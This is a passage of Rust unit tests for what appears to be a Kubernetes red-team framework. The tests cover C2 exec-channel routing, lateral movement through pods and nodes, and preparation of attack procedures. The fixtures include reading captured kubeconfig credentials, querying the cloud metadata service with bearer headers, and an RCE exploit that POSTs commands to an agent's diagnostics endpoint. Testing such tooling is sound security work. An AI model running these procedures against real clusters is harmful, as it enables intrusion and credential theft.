    // Also inject a direct non-pod edge to redis (can appear from broad
    // inferred permissions), but follow-up should still prefer last foothold.
    push_exec_edge(&mut campaign, "sa/default/other", &redis_id);

    // Most recent command executed on entry-hall.
    campaign.execution_records.push(ExecutionRecord {
        participant: None,
        id: "cmd-followup-1".to_string(),
        ttp_id: "x".to_string(),
        ttp_name: "x".to_string(),
        tactic: "Discovery".to_string(),
        target_id: entry_id.clone(),
        exec_system_id: BUILTIN_C2_ID.to_string(),
        execution_environment: None,
        transport_environment: None,
        auth_identity_id: None,
        procedure_id: "shell".to_string(),
        command: "id".to_string(),
        args: HashMap::new(),
        success: true,
        partial: false,
        exit_code: 0,
        results: vec![],
        fail_reason: String::new(),
        started_at_ms: 1,
        completed_at_ms: 2,
        is_cleanup: false,
        reasoning: String::new(),
        discovered_entities: vec![],
        discovered_relations: vec![],
    });

    let ch = campaign
        .resolve_exec_channel(&redis_id)
        .expect("should resolve follow-up channel");
    assert_eq!(ch.backend_id, BUILTIN_C2_ID);
    assert_eq!(
        ch.hops,
        vec![entry_id],
        "follow-up should keep the foothold chain"
    );
}

#[test]
fn resolve_exec_channel_resolves_via_service_account_uses_relation() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));

    // Pod that uses the SA and has a direct exec channel
    let pod = Pod::new("player-pod", "dungeon");
    let pod_id = pod.entity_id().0.clone();
    campaign.entities.insert_typed(pod);

    let sa_id = "ns/dungeon/sa/player";
    push_exec_edge(&mut campaign, "sa/default/ran", &pod_id);
    push_relation(&mut campaign, &Uses::new(&pod_id, sa_id));

    let ch = campaign
        .resolve_exec_channel(sa_id)
        .expect("should resolve via pod uses SA");
    assert_eq!(ch.backend_id, BUILTIN_C2_ID);
    assert_eq!(
        ch.exec_target_id.as_deref(),
        Some(pod_id.as_str()),
        "exec_target_id must be the pod, not the SA"
    );
}

#[test]
fn resolve_exec_channel_uses_active_pod_session_for_service_account_target() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    let mut pod = Pod::new("player-pod", "dungeon");
    let pod_id = pod.entity_id().0.clone();
    pod.system.sessions.push(SessionInfo {
        id: "shell-1".to_string(),
        kind: "tcp".to_string(),
        port: Some(4444),
        status: SessionStatus::Active,
    });
    campaign.entities.insert_typed(pod);

    let sa_id = "ns/dungeon/sa/player";
    push_relation(&mut campaign, &Uses::new(&pod_id, sa_id));

    let ch = campaign
        .resolve_exec_channel(sa_id)
        .expect("should resolve through the pod's active session");
    assert_eq!(ch.backend_id, "session/shell-1");
    assert_eq!(ch.exec_target_id.as_deref(), Some(pod_id.as_str()));
}

#[test]
fn resolve_exec_channel_errors_when_no_path_in_graph() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    let pod = Pod::new("orphan", "default");
    let target_id = pod.entity_id().0.clone();
    campaign.entities.insert_typed(pod);

    let result = campaign.resolve_exec_channel(&target_id);
    assert!(result.is_err(), "expected Err when no exec relations exist");
}

// ---------------------------------------------------------------------------
// resolve_exec_source tests
// ---------------------------------------------------------------------------

#[test]
fn resolve_exec_source_finds_pod_via_can_exec_relation_only() {
    // This is the key regression: entry-hall is accessible via k8s.can-exec but
    // has never had `id` run on it, so access_level is not set.
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    let pod = Pod::new("entry-hall-xyz", "default");
    let pod_id = pod.entity_id().0.clone();
    campaign.entities.insert_typed(pod);
    // C2 (non-pod) has exec access to the pod.
    push_exec_edge(&mut campaign, "sa/default/ran", &pod_id);

    let ch = campaign
        .resolve_exec_source()
        .expect("should find source via relation");
    assert_eq!(ch.backend_id, BUILTIN_C2_ID);
    assert_eq!(ch.exec_target_id.as_deref(), Some(pod_id.as_str()));
}

#[test]
fn resolve_exec_source_prefers_most_recently_used_pod() {
    use crate::execution_record::ExecutionRecord;
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));

    let pod_a = Pod::new("pod-a", "default");
    let pod_b = Pod::new("pod-b", "default");
    let id_a = pod_a.entity_id().0.clone();
    let id_b = pod_b.entity_id().0.clone();
    campaign.entities.insert_typed(pod_a);
    campaign.entities.insert_typed(pod_b);

    push_exec_edge(&mut campaign, "sa/default/ran", &id_a);
    push_exec_edge(&mut campaign, "sa/default/ran", &id_b);

    // Most recent execution was on pod-b
    campaign.execution_records.push(ExecutionRecord {
        participant: None,
        id: "cmd-1".to_string(),
        ttp_id: "x".to_string(),
        ttp_name: "x".to_string(),
        tactic: "Execution".to_string(),
        target_id: id_a.clone(),
        exec_system_id: BUILTIN_C2_ID.to_string(),
        execution_environment: None,
        transport_environment: None,
        auth_identity_id: None,
        procedure_id: "shell".to_string(),
        command: "id".to_string(),
        args: HashMap::new(),
        success: true,
        partial: false,
        exit_code: 0,
        results: vec![],
        fail_reason: String::new(),
        started_at_ms: 1,
        completed_at_ms: 2,
        is_cleanup: false,
        reasoning: String::new(),
        discovered_entities: vec![],
        discovered_relations: vec![],
    });
    campaign.execution_records.push(ExecutionRecord {
        participant: None,
        id: "cmd-2".to_string(),
        ttp_id: "x".to_string(),
        ttp_name: "x".to_string(),
        tactic: "Discovery".to_string(),
        target_id: id_b.clone(),
        exec_system_id: BUILTIN_C2_ID.to_string(),
        execution_environment: None,
        transport_environment: None,
        auth_identity_id: None,
        procedure_id: "shell".to_string(),
        command: "hostname".to_string(),
        args: HashMap::new(),
        success: true,
        partial: false,
        exit_code: 0,
        results: vec![],
        fail_reason: String::new(),
        started_at_ms: 3,
        completed_at_ms: 4,
        is_cleanup: false,
        reasoning: String::new(),
        discovered_entities: vec![],
        discovered_relations: vec![],
    });

    let ch = campaign.resolve_exec_source().expect("should find source");
    assert_eq!(
        ch.exec_target_id.as_deref(),
        Some(id_b.as_str()),
        "should prefer most recently targeted pod"
    );
}

#[test]
fn resolve_exec_source_finds_pod_via_rce_can_exec_transitively() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));

    // C2 can exec into pod-a.
    let pod_a = Pod::new("pod-a", "default");
    let id_a = pod_a.entity_id().0.clone();
    campaign.entities.insert_typed(pod_a);
    push_exec_edge(&mut campaign, "sa/default/ran", &id_a);

    // pod-a has rce.can-exec to pod-b (lateral movement already done)
    let pod_b = Pod::new("pod-b", "redis");
    let id_b = pod_b.entity_id().0.clone();
    campaign.entities.insert_typed(pod_b);
    push_relation(&mut campaign, &RceCanExec::new(&id_a, &id_b));

    // Both are reachable; without execution history pod-a is returned (first in BFS seed)
    let ch = campaign.resolve_exec_source().expect("should find source");
    assert_eq!(ch.backend_id, BUILTIN_C2_ID);
    assert!(ch.exec_target_id.is_some());
}

#[test]
fn resolve_exec_source_prefers_direct_foothold_over_transitive_pod() {
    // Regression: if redis is only reachable via entry-hall, lateral movement
    // must still execute FROM entry-hall. Picking redis as a direct source
    // makes BuiltinC2 attempt C2 -> redis directly and fail.
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));

    let entry = Pod::new("entry-hall", "default");
    let entry_id = entry.entity_id().0.clone();
    campaign.entities.insert_typed(entry);
    push_exec_edge(&mut campaign, "sa/default/ran", &entry_id);

    // redis is reachable only through entry-hall, but appears more privileged.
    let mut redis = Pod::new("redis", "default");
    redis.system.access_level = AccessLevel::Exec;
    let redis_id = redis.entity_id().0.clone();
    campaign.entities.insert_typed(redis);
    push_relation(&mut campaign, &RceCanExec::new(&entry_id, &redis_id));

    let ch = campaign
        .resolve_exec_source()
        .expect("should choose a direct foothold source");
    assert_eq!(ch.backend_id, BUILTIN_C2_ID);
    assert_eq!(ch.exec_target_id.as_deref(), Some(entry_id.as_str()));
}

#[test]
fn resolve_exec_source_errors_with_no_reachable_pod() {
    let campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    // No pods, no relations
    let result = campaign.resolve_exec_source();
    assert!(result.is_err(), "should fail when no reachable pod exists");
}

#[test]
fn resolve_exec_source_uses_node_as_direct_foothold() {
    // A K8sNode that the C2 can exec into through a genuine host session
    // should be returned as a valid lateral-movement source, not ignored.
    use ran_domain::K8sNode;
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    let node = K8sNode::new("worker-1");
    let node_id = node.entity_id().0.clone();
    campaign.entities.insert_typed(node);
    // Non-system source → node target exec edge.
    push_relation(
        &mut campaign,
        &ran_domain::SessionChannel::new(BUILTIN_C2_ID, &node_id, "session/host"),
    );

    let ch = campaign
        .resolve_exec_source()
        .expect("node should be a valid exec source");
    assert_eq!(ch.backend_id, "session/host");
    assert_eq!(ch.exec_target_id.as_deref(), Some(node_id.as_str()));
}

#[test]
fn resolve_exec_channel_seeds_include_node_for_dijkstra() {
    // When a Node is a direct foothold seed, Dijkstra should be able to route
    // through it to reach a pod connected via an exec-channel edge.
    use ran_domain::K8sNode;
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));

    let node = K8sNode::new("worker-1");
    let node_id = node.entity_id().0.clone();
    campaign.entities.insert_typed(node);

    let target_pod = Pod::new("victim", "default");
    let target_id = target_pod.entity_id().0.clone();
    campaign.entities.insert_typed(target_pod);

    // C2 → node (direct exec), node → victim pod (exec-channel edge).
    push_relation(
        &mut campaign,
        &ran_domain::SessionChannel::new(BUILTIN_C2_ID, &node_id, "session/host"),
    );
    push_exec_edge(&mut campaign, &node_id, &target_id);

    let ch = campaign
        .resolve_exec_channel(&target_id)
        .expect("should route through node seed to victim pod");
    assert_eq!(ch.backend_id, "session/host");
    assert_eq!(
        ch.hops,
        vec![node_id],
        "node should appear as the single hop"
    );
}

// ---------------------------------------------------------------------------
// prepare_action channel resolution tests
// ---------------------------------------------------------------------------

fn minimal_armory(ttp_id: &str) -> Armory {
    Armory::from_ttps(vec![Ttp {
        procedures: vec![Procedure::new("shell", "id")],
        ..Ttp::new(ttp_id, "Test TTP", "Discovery")
    }])
}

fn action_request(target_id: &str, exec_system_id: Option<&str>) -> ExecuteActionRequest {
    ExecuteActionRequest {
        participant: None,
        action_id: "test-ttp".to_string(),
        target_id: target_id.to_string(),
        exec_system_id: exec_system_id.map(str::to_string),
        auth_identity_id: None,
        procedure_id: None,
        args: HashMap::new(),
        execution_timeout_seconds: None,
        reasoning: None,
    }
}

#[test]
fn prepare_action_applies_custom_execution_timeout() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    let armory = Armory::from_ttps(vec![Ttp {
        procedures: vec![Procedure {
            operation: ProcedureOperation::Noop,
            ..Procedure::new("local", "noop")
        }],
        ..Ttp::new("test-ttp", "Test TTP", "Execution")
    }]);
    let mut request = action_request("k8s/cluster/dev", None);
    request.execution_timeout_seconds = Some(300);

    let exec = campaign.prepare_action(request, &armory).unwrap();

    assert_eq!(exec.execution_timeout_seconds, 300);
}

#[test]
fn captured_kubeconfig_permission_review_uses_its_registered_identity() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    let mut credential =
        K8sCredential::new("https://172.16.0.2:6443").with_name("kubelet.conf (default-context)");
    credential.context_name = Some("default-context".to_string());
    credential.source_path = Some("/etc/kubernetes/kubelet.conf".to_string());
    credential.token = Some("captured-token".to_string());
    credential.has_token = true;
    credential.has_client_certificate = true;
    credential.has_client_key = true;
    let credential_id = credential.entity_id();
    campaign.insert_entity(&credential);

    let armory_path = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../../armory/TTPs");
    let armory = Armory::load_from_dir(armory_path).expect("repository armory should load");
    let request = ExecuteActionRequest {
        participant: None,
        action_id: "check-kubeconfig-permissions".to_string(),
        target_id: credential_id.0.clone(),
        exec_system_id: None,
        auth_identity_id: Some(credential_id.0),
        procedure_id: Some("k8s-client".to_string()),
        args: HashMap::from([("NS".to_string(), "default".to_string())]),
        execution_timeout_seconds: None,
        reasoning: None,
    };

    let exec = campaign.prepare_action(request, &armory).unwrap();

    assert_eq!(exec.exec_system_id, BUILTIN_C2_ID);
    assert!(exec.exec_chain.is_empty());
    assert_eq!(exec.procedure.command, "k8sSelfSubjectRulesReview(default)");
}

#[test]
fn captured_kubeconfig_permission_review_can_use_local_kubectl() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    let mut credential =
        K8sCredential::new("https://172.16.0.2:6443").with_name("admin.conf (default-context)");
    credential.context_name = Some("default-context".to_string());
    credential.token = Some("captured-token".to_string());
    credential.has_token = true;
    let credential_id = credential.entity_id();
    campaign.insert_entity(&credential);

    let armory_path = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../../armory/TTPs");
    let armory = Armory::load_from_dir(armory_path).expect("repository armory should load");
    let exec = campaign
        .prepare_action(
            ExecuteActionRequest {
                participant: None,
                action_id: "check-kubeconfig-permissions".to_string(),
                target_id: credential_id.0.clone(),
                exec_system_id: None,
                auth_identity_id: Some(credential_id.0),
                procedure_id: Some("kubectl".to_string()),
                args: HashMap::from([("NS".to_string(), "default".to_string())]),
                execution_timeout_seconds: None,
                reasoning: None,
            },
            &armory,
        )
        .expect("captured kubeconfig should prepare the local kubectl procedure");

    assert_eq!(exec.exec_system_id, BUILTIN_C2_ID);
    assert!(exec.exec_chain.is_empty());
    assert!(matches!(
        exec.operation,
        ExecutionOperation::KubernetesCommand { .. }
    ));
    assert!(exec.procedure.command.contains(
        "printf '%s\\n' '{\"apiVersion\":\"authorization.k8s.io/v1\",\"kind\":\"SelfSubjectRulesReview\",\"spec\":{\"namespace\":\"default\"}}' | kubectl --kubeconfig \"$KUBECONFIG\" --context default-context create -f - -o json"
    ));
    assert!(!exec.procedure.command.contains("EOF"));
    assert!(!exec.procedure.command.contains("chroot"));
}

#[test]
fn local_kubeconfig_read_uses_local_shell_without_a_session() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    campaign
        .entities
        .insert_typed(OperatorHost::new("Operator Host"));

    let mut pod = Pod::new("foothold", "default");
    pod.system.sessions.push(SessionInfo {
        id: "live".to_string(),
        kind: "tcp".to_string(),
        port: Some(1337),
        status: SessionStatus::Active,
    });
    campaign.entities.insert_typed(pod);

    let armory = Armory::from_ttps(vec![Ttp {
        procedures: vec![Procedure {
            is_local_command: Some(true),
            ..Procedure::new("cat", "cat \"/tmp/config\"")
        }],
        ..Ttp::new(
            "read-local-kubeconfig",
            "Read Local Kubeconfig",
            "Credential Access",
        )
    }]);
    let exec = campaign
        .prepare_action(
            ExecuteActionRequest {
                participant: None,
                action_id: "read-local-kubeconfig".to_string(),
                target_id: "system/operator-host".to_string(),
                exec_system_id: None,
                auth_identity_id: None,
                procedure_id: None,
                args: HashMap::new(),
                execution_timeout_seconds: None,
                reasoning: None,
            },
            &armory,
        )
        .expect("local kubeconfig read should prepare without graph routing");

    assert_eq!(exec.exec_system_id, BUILTIN_C2_ID);
    assert!(exec.exec_chain.is_empty());
    assert_eq!(exec.target_id, "system/operator-host");
    assert!(matches!(
        exec.operation,
        ExecutionOperation::LocalShell { ref command }
            if command == "cat \"/tmp/config\""
    ));
}

#[test]
fn prepare_action_rejects_out_of_range_execution_timeout() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    let armory = minimal_armory("test-ttp");
    let mut request = action_request("k8s/cluster/dev", None);
    request.execution_timeout_seconds = Some(3601);

    assert!(matches!(
        campaign.prepare_action(request, &armory),
        Err(ExecuteActionError::InvalidInput(message))
            if message.contains("executionTimeoutSeconds")
    ));
}

#[test]
fn prepare_action_rejects_disabled_ttp() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    let mut ttp = Ttp::new("test-ttp", "Test TTP", "Discovery");
    ttp.status = "disabled".to_string();
    let armory = Armory::from_ttps(vec![ttp]);

    assert!(matches!(
        campaign.prepare_action(action_request("k8s/cluster/dev", None), &armory),
        Err(ExecuteActionError::InvalidInput(message)) if message.contains("is disabled")
    ));
}

fn insert_test_auth_service_account(campaign: &mut Campaign) -> String {
    let mut account = ServiceAccount::new("operator", "default");
    account.token = Some(ServiceAccountToken {
        jwt: JwToken {
            raw: "header.payload.signature".to_string(),
            ..Default::default()
        },
        namespace: "default".to_string(),
        service_account_name: "operator".to_string(),
        ..Default::default()
    });
    let id = account.entity_id().0;
    campaign.entities.insert_typed(account);
    id
}

#[test]
fn record_preparation_failure_preserves_known_ttp_and_request_context() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    let armory = Armory::from_ttps(vec![Ttp::new(
        "test-ttp",
        "Test Preparation Failure",
        "Discovery",
    )]);
    let request = ExecuteActionRequest {
        participant: None,
        action_id: "test-ttp".to_string(),
        target_id: "ns/default/pod/demo".to_string(),
        exec_system_id: Some("custom-backend".to_string()),
        auth_identity_id: Some("operator-kubeconfig".to_string()),
        procedure_id: Some("shell".to_string()),
        args: HashMap::from([("Namespace".to_string(), "default".to_string())]),
        execution_timeout_seconds: None,
        reasoning: Some("verify unavailable channel".to_string()),
    };
    let error = ExecuteActionError::NoExecChannel("no route to target".to_string());

    let (record, ttp) = campaign.record_preparation_failure(&request, &armory, &error);

    assert!(record.id.starts_with("cmd-"));
    assert_eq!(record.ttp_id, "test-ttp");
    assert_eq!(record.ttp_name, "Test Preparation Failure");
    assert_eq!(record.tactic, "Discovery");
    assert_eq!(record.target_id, "ns/default/pod/demo");
    assert_eq!(record.exec_system_id, "custom-backend");
    assert_eq!(
        record.auth_identity_id.as_deref(),
        Some("operator-kubeconfig")
    );
    assert_eq!(record.procedure_id, "shell");
    assert_eq!(record.args, request.args);
    assert_eq!(record.reasoning, "verify unavailable channel");
    assert!(record.command.is_empty());
    assert!(!record.success);
    assert_eq!(record.exit_code, -1);
    assert_eq!(record.results, vec!["no route to target"]);
    assert_eq!(record.fail_reason, "no route to target");
    assert_eq!(record.started_at_ms, record.completed_at_ms);
    assert!(!record.is_cleanup);
    assert_eq!(ttp.id, "test-ttp");
    assert_eq!(ttp.name, "Test Preparation Failure");
    assert_eq!(campaign.get_execution_records().len(), 1);
    assert_eq!(campaign.get_execution_records()[0].id, record.id);
    assert!(campaign.get_open_steps().is_empty());
}

#[test]
fn record_preparation_failure_normalizes_declared_k8s_auth_parameter() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    let armory = minimal_armory("test-ttp");
    let request = ExecuteActionRequest {
        participant: None,
        action_id: "test-ttp".to_string(),
        target_id: "ns/default/pod/demo".to_string(),
        exec_system_id: None,
        auth_identity_id: None,
        procedure_id: None,
        args: HashMap::from([("K8S_AUTH".to_string(), "ns/default/sa/operator".to_string())]),
        execution_timeout_seconds: None,
        reasoning: None,
    };

    let (record, _) = campaign.record_preparation_failure(
        &request,
        &armory,
        &ExecuteActionError::InvalidInput("invalid identity".to_string()),
    );

    assert_eq!(
        record.auth_identity_id.as_deref(),
        Some("ns/default/sa/operator")
    );
    assert!(!record.args.contains_key("K8S_AUTH"));
}

#[test]
fn record_preparation_failure_synthesizes_ttp_for_every_error_variant() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    let armory = Armory::from_ttps(Vec::new());
    let request = ExecuteActionRequest {
        participant: None,
        action_id: "unknown-ttp".to_string(),
        target_id: "unknown-target".to_string(),
        exec_system_id: None,
        auth_identity_id: None,
        procedure_id: None,
        args: HashMap::new(),
        execution_timeout_seconds: None,
        reasoning: None,
    };
    let errors = [
        ExecuteActionError::InvalidInput("invalid input".to_string()),
        ExecuteActionError::NotFound("not found".to_string()),
        ExecuteActionError::NoExecChannel("no channel".to_string()),
        ExecuteActionError::InvariantViolation("invariant violation".to_string()),
    ];

    for (index, error) in errors.iter().enumerate() {
        let expected_reason = match error {
            ExecuteActionError::InvalidInput(reason)
            | ExecuteActionError::NotFound(reason)
            | ExecuteActionError::NoExecChannel(reason)
            | ExecuteActionError::InvariantViolation(reason) => reason,
        };
        let (record, ttp) = campaign.record_preparation_failure(&request, &armory, error);

        assert_eq!(record.fail_reason, *expected_reason);
        assert_eq!(record.results, vec![expected_reason.clone()]);
        assert_eq!(record.ttp_id, "unknown-ttp");
        assert_eq!(record.ttp_name, "unknown-ttp");
        assert!(record.tactic.is_empty());
        assert!(record.exec_system_id.is_empty());
        assert!(record.procedure_id.is_empty());
        assert!(!record.success);
        assert_eq!(record.exit_code, -1);
        assert_eq!(ttp.id, "unknown-ttp");
        assert_eq!(ttp.name, "unknown-ttp");
        assert!(ttp.tactic.is_empty());
        assert_eq!(campaign.get_execution_records().len(), index + 1);
    }

    assert!(campaign.get_open_steps().is_empty());
}

#[test]
fn prepare_action_auto_resolves_channel_from_graph() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    let pod = Pod::new("demo", "default");
    let target_id = pod.entity_id().0.clone();
    campaign.entities.insert_typed(pod);
    push_exec_edge(&mut campaign, "sa/default/ran", &target_id);

    let armory = minimal_armory("test-ttp");
    let exec = campaign
        .prepare_action(action_request(&target_id, None), &armory)
        .expect("should prepare action");

    assert_eq!(exec.exec_system_id, BUILTIN_C2_ID);
}

#[test]
fn prepare_action_treats_blank_procedure_id_as_automatic_selection() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    let pod = Pod::new("demo", "default");
    let target_id = pod.entity_id().0.clone();
    campaign.entities.insert_typed(pod);
    push_exec_edge(&mut campaign, "sa/default/ran", &target_id);

    let armory = minimal_armory("test-ttp");
    let mut request = action_request(&target_id, None);
    request.procedure_id = Some("  ".to_string());
    let exec = campaign
        .prepare_action(request, &armory)
        .expect("blank procedure ID should select the first procedure");

    assert_eq!(exec.procedure.id, "shell");
}

#[test]
fn prepare_action_selects_backend_recommended_procedure() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    let mut pod = Pod::new("demo", "default");
    pod.system.access_level = AccessLevel::Exec;
    pod.system
        .binaries
        .insert("ip".to_string(), BinaryPresence::Absent);
    pod.system.binaries.insert(
        "hostname".to_string(),
        BinaryPresence::Present("/bin/hostname".into()),
    );
    let target_id = pod.entity_id().0.clone();
    campaign.entities.insert_typed(pod);
    push_exec_edge(&mut campaign, "sa/default/ran", &target_id);

    let armory = Armory::from_ttps(vec![Ttp {
        procedures: vec![
            Procedure {
                tool: Some("ip".to_string()),
                ..Procedure::new("ip", "ip address")
            },
            Procedure {
                tool: Some("hostname".to_string()),
                ..Procedure::new("hostname", "hostname -i")
            },
        ],
        ..Ttp::new("test-ttp", "Test TTP", "Discovery")
    }]);

    let exec = campaign
        .prepare_action(action_request(&target_id, None), &armory)
        .expect("known-available fallback should be selected");

    assert_eq!(exec.procedure.id, "hostname");
}

#[test]
fn prepare_action_wraps_hops_using_relation_metadata_and_sets_output_transform() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));

    let mut attacker = Pod::new("entry", "default");
    attacker.system.access_level = AccessLevel::Exec;
    let attacker_id = attacker.entity_id().0.clone();
    campaign.entities.insert_typed(attacker);
    push_exec_edge(&mut campaign, "sa/default/ran", &attacker_id);

    let node = K8sNode::new("worker-1");
    let node_id = node.entity_id().0.clone();
    campaign.entities.insert_typed(node);

    let target = Pod::new("victim", "argocd");
    let target_id = target.entity_id().0.clone();
    campaign.entities.insert_typed(target);

    push_relation(
        &mut campaign,
        &ran_domain::KubeletExecSource::new(&attacker_id, &node_id)
            .with_envelope("ran-ws --token test -- ${CMD}")
            .with_output_transform(OutputTransformKind::JsonEnvelope),
    );
    push_kubelet_exec_edge(&mut campaign, &node_id, &target_id);

    let armory = minimal_armory("test-ttp");
    let exec = campaign
        .prepare_action(action_request(&target_id, None), &armory)
        .expect("should prepare action over kubelet chain");

    assert_eq!(exec.exec_system_id, BUILTIN_C2_ID);
    assert_eq!(exec.exec_chain, vec![attacker_id, node_id, target_id]);
    assert_eq!(
        exec.output_transform,
        Some(c2::OutputTransform::JsonEnvelope),
        "output transform should come from relation metadata"
    );
    assert!(
        exec.procedure.command.contains("ran-ws --token test -- "),
        "outer wrapper should use relation envelope"
    );
    assert!(
        exec.procedure.command.contains("ran-ws --token test -- id"),
        "inner command should be passed through directly for kubelet sink hop"
    );
}

#[test]
fn prepare_action_expands_object_headers_into_multiple_flags() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    let pod = Pod::new("demo", "default");
    let target_id = pod.entity_id().0.clone();
    campaign.entities.insert_typed(pod);
    push_exec_edge(&mut campaign, "sa/default/ran", &target_id);

    let armory = Armory::from_ttps(vec![Ttp {
        params: vec![
            TtpParam {
                name: "URL".to_string(),
                param_type: "string".to_string(),
                description: String::new(),
                required: true,
                default: "https://metadata.google.internal/computeMetadata/v1/project/project-id"
                    .to_string(),
                options: vec![],
            },
            TtpParam {
                name: "HEADERS".to_string(),
                param_type: "object".to_string(),
                description: String::new(),
                required: true,
                default: "{\"Metadata-Flavor\":\"Google\",\"Authorization\":\"Bearer abc\"}"
                    .to_string(),
                options: vec![],
            },
        ],
        procedures: vec![Procedure {
            tool: Some("curl".to_string()),
            ..Procedure::new(
                "curl",
                "curl {% for name, value in HEADERS %} -H \"{{ name }}: {{ value }}\" {% endfor %} \"${URL}\"",
            )
        }],
        ..Ttp::new("http-object-headers", "HTTP Object Headers", "Discovery")
    }]);

    let exec = campaign
        .prepare_action(
            ExecuteActionRequest {
                participant: None,
                action_id: "http-object-headers".to_string(),
                target_id: target_id.clone(),
                exec_system_id: None,
                auth_identity_id: None,
                procedure_id: Some("curl".to_string()),
                args: HashMap::new(),
                execution_timeout_seconds: None,
                reasoning: None,
            },
            &armory,
        )
        .expect("should prepare action with header collection");

    assert!(
        exec.procedure
            .command
            .contains("-H \"Metadata-Flavor: Google\""),
        "expected metadata header in command: {}",
        exec.procedure.command
    );
    assert!(
        exec.procedure
            .command
            .contains("-H \"Authorization: Bearer abc\""),
        "expected authorization header in command: {}",
        exec.procedure.command
    );
}

#[test]
fn prepare_action_materializes_abstract_http_request_procedure() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    let pod = Pod::new("demo", "default");
    let target_id = pod.entity_id().0.clone();
    campaign.entities.insert_typed(pod);
    push_exec_edge(&mut campaign, "sa/default/ran", &target_id);

    let mut ttps = curl_armory().ttps().to_vec();
    ttps.push(Ttp {
        procedures: vec![Procedure {
            tool: Some("curl".to_string()),
            http_request: Some(serde_json::json!({
                "method": "POST",
                "url": "https://k8s-api.local/ssrr",
                "headers": {"Authorization": "Bearer abc"},
                "body": "{\"a\":1}",
                "timeout_seconds": 15,
                "use_ca": false,
                "ca_path": ""
            })),
            ..Procedure::new("curl", "")
        }],
        ..Ttp::new("http-abstract", "HTTP Abstract", "Discovery")
    });
    let armory = Armory::from_ttps(ttps);

    let exec = campaign
        .prepare_action(
            ExecuteActionRequest {
                participant: None,
                action_id: "http-abstract".to_string(),
                target_id,
                exec_system_id: None,
                auth_identity_id: None,
                procedure_id: Some("curl".to_string()),
                args: HashMap::new(),
                execution_timeout_seconds: None,
                reasoning: None,
            },
            &armory,
        )
        .expect("should prepare action with abstract http-request procedure");

    assert!(
        exec.procedure.command.starts_with("curl "),
        "http_request procedure should be materialized via curl tool: {}",
        exec.procedure.command
    );
    assert!(
        exec.procedure
            .command
            .contains("https://k8s-api.local/ssrr"),
        "materialized command should contain request URL: {}",
        exec.procedure.command
    );
}

#[test]
fn abstract_http_rce_effect_preserves_reusable_execution_envelope() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));

    let source = Pod::new("agent-worker", "agent-system");
    let source_id = source.entity_id().0.clone();
    campaign.entities.insert_typed(source);
    push_exec_edge(&mut campaign, BUILTIN_C2_ID, &source_id);

    let mut target = Pod::new("oopservability-agent.10-0-1-213", "oopservability");
    target.system.ips.push("10.0.1.213".parse().unwrap());
    let target_id = target.entity_id().0.clone();
    campaign.entities.insert_typed(target);

    let mut ttps = curl_armory().ttps().to_vec();
    ttps.push(Ttp {
        params: vec![
            TtpParam {
                name: "TARGET".to_string(),
                param_type: "string".to_string(),
                description: String::new(),
                required: true,
                default: "${TARGET.IP}".to_string(),
                options: vec![],
            },
            TtpParam {
                name: "CMD".to_string(),
                param_type: "string".to_string(),
                description: String::new(),
                required: true,
                default: "id".to_string(),
                options: vec![],
            },
        ],
        effects: vec!["rce.can-exec(${SRC}, ${TARGET_ID})".to_string()],
        procedures: vec![Procedure {
            tool: Some("curl".to_string()),
            run_on_target: Some(false),
            http_request: Some(serde_json::json!({
                "method": "POST",
                "url": "http://${TARGET}:8080/api/v1/diagnostics/run",
                "headers": {"Content-Type": "application/json"},
                "body": r#"{"command": {{ CMD | json_encode }}}"#,
                "timeout_seconds": 30,
                "follow_redirects": false,
                "response_output_field": "output"
            })),
            ..Procedure::new("curl", "")
        }],
        ..Ttp::new(
            "exploit-oopservability-agent-rce",
            "Exploit Oopservability Agent RCE",
            "Lateral Movement",
        )
    });
    let armory = Armory::from_ttps(ttps);

    let exploit = campaign
        .prepare_action(
            ExecuteActionRequest {
                participant: None,
                action_id: "exploit-oopservability-agent-rce".to_string(),
                target_id: target_id.clone(),
                exec_system_id: None,
                auth_identity_id: None,
                procedure_id: None,
                args: HashMap::new(),
                execution_timeout_seconds: None,
                reasoning: None,
            },
            &armory,
        )
        .expect("abstract HTTP exploit should be prepared");

    let envelope = exploit
        .args
        .get("PROCEDURE_CMD")
        .expect("prepared exploit should retain a reusable command envelope");
    assert!(
        envelope.starts_with("curl "),
        "unexpected envelope: {envelope}"
    );
    assert!(
        envelope
            .split_whitespace()
            .any(|argument| argument == "--fail"),
        "HTTP errors must make the exploit procedure fail: {envelope}"
    );
    assert!(
        envelope.contains("${CMD_JSON}"),
        "unexpected envelope: {envelope}"
    );
    assert_eq!(
        exploit.output_transform,
        Some(OutputTransformKind::JsonField {
            field: "output".to_string()
        })
    );

    let processing = campaign
        .on_ttp_executed(
